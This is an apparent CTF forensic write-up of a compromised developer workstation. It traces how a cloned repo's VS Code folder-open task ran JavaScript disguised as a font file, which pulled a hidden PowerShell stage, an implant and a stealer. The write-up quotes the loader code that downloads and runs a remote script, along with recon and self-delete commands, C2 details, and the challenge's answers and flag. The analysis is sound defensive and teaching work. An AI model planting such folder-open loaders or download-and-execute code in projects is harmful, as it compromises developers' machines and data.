# Zero Hour

**Event:** bi0sCTF 2026
**Category:** DFIR
**Flag:** `bi0sctf{1nv3st1gat110n_r3v3al3d_th3_truth_gg5_829471}`

---

> A developer's workstation has been compromised following routine development
> activity. Examine the provided evidence to uncover exactly what occurred on the system.

## Summary

The handout is a 49 GiB E01 image of a Windows 10 workstation, `DESKTOP-DUAAKG6`, used by `kimsh`.
The developer cloned a GitHub repo and opened it in VS Code. The repo's `.vscode/tasks.json`
had a task set to run on folder open. That task ran a JavaScript file disguised as the font
`inter.woff2`. The script pulled a PowerShell stage. The stage dropped an implant,
`WindowsUpdate.exe`, which set up persistence, ran recon commands and pulled down a stealer,
`WarFault.exe`. WarFault copied the user's files to `C:\Temp`, zipped them with 7-Zip and
deleted itself.

The flag comes from a netcat checker that asks 14 questions. Most answers come from Security
event 4688 (process creation, with command lines turned on). Prefetch gives the run times
and counts. Two answers, the C2 port and the exfil endpoint, are only in the binaries.

## Evidence

```
Zero Hour.E01   FTK Imager 4.7.3.81, single segment, deflate
                logical NTFS volume (no partition table), 103,678,437 sectors
                stored MD5 9d1d9398d8c8b9c2dbd3117ae40044eb  (ewfverify: SUCCESS)
```

The Sleuth Kit reads the E01 directly, so nothing needs mounting:

```bash
fls -r -m C: "Zero Hour.E01" > body.txt     # full bodyfile
icat "Zero Hour.E01" <inode> > out           # pull single files
```

From there I extracted the registry hives, `Security.evtx`, the PowerShell and Defender
logs, Edge `History`, PSReadLine history, the prefetch files and the malware. The host
time zone is **India Standard Time (UTC+5:30)**, from
`SYSTEM\ControlSet001\Control\TimeZoneInformation`. All the times below are UTC, which is
what the checker wants.

## Initial access: the repo

PSReadLine history (`ConsoleHost_history.txt`) is short:

```powershell
cd .\Documents\Projects\
git clone https://github.com/y0r111/atlas.git
```

`atlas/.git/logs/HEAD` puts the clone at 13:02:32. Edge `History` shows the user visiting
`github.com/y0r111/atlas` a minute earlier. Inside the repo, `.vscode/tasks.json`:

```json
{
  "label": "Build",
  "type": "shell",
  "command": "node",
  "args": ["${workspaceFolder}/assets/fonts/inter.woff2"],
  "runOptions": { "runOn": "folderOpen" }
}
```

`runOn: folderOpen` runs the task as soon as the folder is opened in VS Code. A real
`inter.woff2` is a binary font. This one is 1,279 bytes of JavaScript:

```js
const url = "http://172.31.57.172:8000/Serv1ce.ps1";
const destination = path.join(os.tmpdir(), "Serv1ce.ps1");
http.get(url, (response) => {
    ...
    execFile("powershell.exe",
        ["-NoProfile", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-File", destination],
        { timeout: 20000, windowsHide: true },
        () => setTimeout(() => fs.unlinkSync(destination), 3000));
});
```

It downloads `Serv1ce.ps1` (note the `1`), runs it hidden and deletes it 3 seconds later.

The checker wants `inter.woff2` as the artifact that "initiated the compromise".
`tasks.json` is only the trigger, and the checker rejected it.

## The process chain (Security 4688)

Command-line auditing was on, so Security.evtx records the whole chain with parent PIDs:

| UTC | Process (pid) | Parent |
|---|---|---|
| 13:18:46 | `powershell.exe -Command node C:\Users\kimsh\Documents\Projects\atlas/assets/fonts/inter.woff2` (0x2580) | `Code.exe` 0x1990 (VS Code's terminal host) |
| 13:19:49 | `node.exe ...\inter.woff2` (0xd94) | powershell 0x2580 |
| 13:19:58 | `powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\kimsh\AppData\Local\Temp\Serv1ce.ps1` (0x4c4) | node |
| 13:20:17 | `C:\Users\kimsh\AppData\Local\Temp\WindowsUpdate.exe /quiet` (0x135c) | powershell 0x4c4 |
| 13:20:29 | `cmd.exe /c "whoami" > c:\temp\cmd_out.txt 2>&1` | WindowsUpdate |
| 13:20:35 | `cmd.exe /c "ipconfig" > c:\temp\cmd_out.txt 2>&1` | WindowsUpdate |
| 13:20:37 | `cmd.exe /c "dir" > ...` (again at 13:21:15 and 13:21:18) | WindowsUpdate |
| 13:20:54 | `C:\Users\kimsh\AppData\Local\Temp\WarFault.exe` (0x23a0) | WindowsUpdate |
| 13:21:40 | `cmd /c powershell -command "& 'C:\Program Files\7-Zip\7z.exe' a 'C:\Temp\data.zip' 'C:\Temp\browser_data'"` | WarFault |
| 13:21:44 | `cmd.exe /c "netstat" > c:\temp\cmd_out.txt 2>&1` | WindowsUpdate |
| 13:21:45 | `7z.exe a C:\Temp\data.zip C:\Temp\browser_data` | powershell |
| 13:26:03 | `powershell -WindowStyle Hidden -Command "Start-Sleep -Seconds 2; Remove-Item -LiteralPath '...\Temp\WarFault.exe' -Force"` | WarFault |
| 13:52:37 | `...\Temp\WindowsUpdate.exe` | `explorer.exe` (Run key, after a reboot) |
| 13:52:40 | `...\Startup\WindowsUpdate.exe` | `explorer.exe` (Startup folder) |

Copilot was running inside VS Code (`copilot-runtime.exe`, started at 13:15:27). It's a
red herring. Nothing in the chain descends from it. The parent, pid 0x1990, is the same
Code.exe that spawned the integrated-terminal shells, and that's the process that runs
tasks. VS Code read `tasks.json` at 13:18:42, four seconds before the PowerShell started.

## Prefetch

No prefetch parser was installed, so I wrote a small LZXPRESS-Huffman (MAM) decoder
(`work/pfparse.py`). The run counts match the 4688 events:

| Prefetch | Runs | Last run times (UTC) | Notes |
|---|---|---|---|
| `WINDOWSUPDATE.EXE-C210D63B.pf` | 2 | 13:20:17, 13:52:37 | refs the `%TEMP%` and Startup paths, plus `%TEMP%\LIBCRYPTO-4-X64.DLL` |
| `WARFAULT.EXE-4C9A2E13.pf` | 1 | 13:20:54 | |
| `7Z.EXE-E3EC114E.pf` | 1 | 13:21:45 | lists everything staged under `\TEMP\BROWSER_DATA\` |

The 7z prefetch lists the files that were stolen. Despite the folder name there were no
browser databases (Chrome isn't installed). WarFault copied Desktop, Documents and
Downloads: `credentials_old.txt`, `token.txt`, `backup_november.zip`, `Q4_roadmap.csv`,
`VPN_setup.pdf` and all seven project folders.

## Persistence

`WindowsUpdate.exe` installs itself two ways:

- `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` value `WindowsUpdate` =
  `C:\Users\kimsh\AppData\Local\Temp\WindowsUpdate.exe`
- a byte-identical copy at
  `C:\Users\kimsh\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\WindowsUpdate.exe`

The MFT shows the Startup copy created at **13:20:17**, the same second the implant
started. That's the "persistence first established" time. The Run key's LastWrite is
14:07:25, which is later, so don't use it. The machine rebooted at about 13:50, and both
entries fired at logon (13:52:37 and 13:52:40), which proves the persistence works.

## Reversing the two binaries

The C2 port and the exfil endpoint aren't in any log. Both are in the binaries.

`WindowsUpdate.exe` (86,408 B, MD5 `231bf0675b14cc3c4257fe3d324bbac4`, PE32+, MinGW,
OpenSSL):

```
$ strings -a WindowsUpdate.exe
BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA        <- 32 chars = AES-256 key (EVP_aes_256_cbc imported)
172.31.57.172
http://172.31.57.172:8000/WarFault.exe
connect_to_c2
c:\temp\rat.log
cmd.exe /c "%s" > c:\temp\cmd_out.txt 2>&1
```

The port is not a string. It's the constant passed to `htons` in `connect_to_c2`:

```
1400018db:  mov  $0x1f90,%ecx        ; 0x1f90 = 8080
1400018e0:  call *__imp_htons
```

So the C2 is **172.31.57.172:8080**. Port 8000 on the same host is only the HTTP server
that serves the payloads.

`WarFault.exe` (92,619 B, MD5 `885d408bbfb90534fe42dbfbe2593adb`) deleted itself from
`%TEMP%`, but the HTTP download left a copy in the IE cache:
`INetCache\IE\40I7461Y\WarFault[1].exe`. It reads the same way:

```
$ strings -a WarFault.exe | grep -E '[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+'
192.168.1.42
$ objdump -d WarFault.exe | grep -B30 '<__imp_htons>' | grep '\$0x'
140001824:  mov  $0x152a,%ecx        ; 0x152a = 5418
```

The exfil destination is **192.168.1.42:5418**.

## Things that look suspicious but aren't

- **The FTK/Exterro PowerShell** (`Clear-WindowsDefenderExcl.txt`,
  `Get-MpPreference`/`Remove-MpPreference`). This is the acquisition tool cleaning up its own
  Defender exclusions. It's not the attacker tampering with Defender.
- **RUXIM / PLUGScheduler** (a scheduled task installed by msiexec at 14:10–14:18). It's
  the legitimate Windows update helper.
- **The USN journal.** It only covers 13:58–16:57, so it starts after the attack and has
  no records for any of the attacker's files.
- **Carving.** `Serv1ce.ps1`, `data.zip`, `cmd_out.txt` and all of `C:\Temp` are gone. A
  full pass over the 18 GiB of unallocated space found nothing. None of the questions need
  them.

## Checker

Run `nc 3.111.13.29 <port>` and pick menu option **2** (option 1 is The Assailant). Each
question comes after a `a % b = ?` proof-of-work. A wrong answer only sends you back to the
menu, so I replayed the known answers with `work/step.py` and stopped at each new question.

| # | Question | Answer |
|---|---|---|
| 1 | Filename of the artifact that initiated the compromise | `inter.woff2` |
| 2 | URL `inter.woff2` uses for the next stage | `http://172.31.57.172:8000/Serv1ce.ps1` |
| 3 | Primary malicious executable | `WindowsUpdate.exe` |
| 4 | When it first ran (UTC) | `04-12-2026 13:20:17` |
| 5 | When persistence was first set up, and the user | `04-12-2026 13:20:17_kimsh` |
| 6 | Primary C2 ip:port | `172.31.57.172:8080` |
| 7 | C2 encryption key | `BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA` |
| 8 | Commands run, in order | `whoami,ipconfig,dir,netstat` |
| 9 | Recon output file | `C:\Temp\cmd_out.txt` |
| 10 | When the secondary executable first ran (UTC) | `04-12-2026 13:20:54` |
| 11 | Path of the data-collection executable | `C:\Users\kimsh\AppData\Local\Temp\WarFault.exe` |
| 12 | File prepared for exfiltration | `C:\Temp\data.zip` |
| 13 | Exfiltration ip:port | `192.168.1.42:5418` |
| 14 | Unique malicious executables run | `2` |

```
All answers are correct!
Flag: bi0sctf{1nv3st1gat110n_r3v3al3d_th3_truth_gg5_829471}
```

## Takeaways

- With 4688 command-line auditing turned on, Security.evtx gives you the whole chain. Start
  there before any carving.
- Ports often aren't strings. Find the constant loaded before the `htons` call.
- Check which process is really the parent before you blame something. Copilot was there,
  but it wasn't the attack path.
- For "first established" questions, use the MFT creation time. A registry LastWrite is
  only the last time the key changed.

## Flag

`bi0sctf{1nv3st1gat110n_r3v3al3d_th3_truth_gg5_829471}`
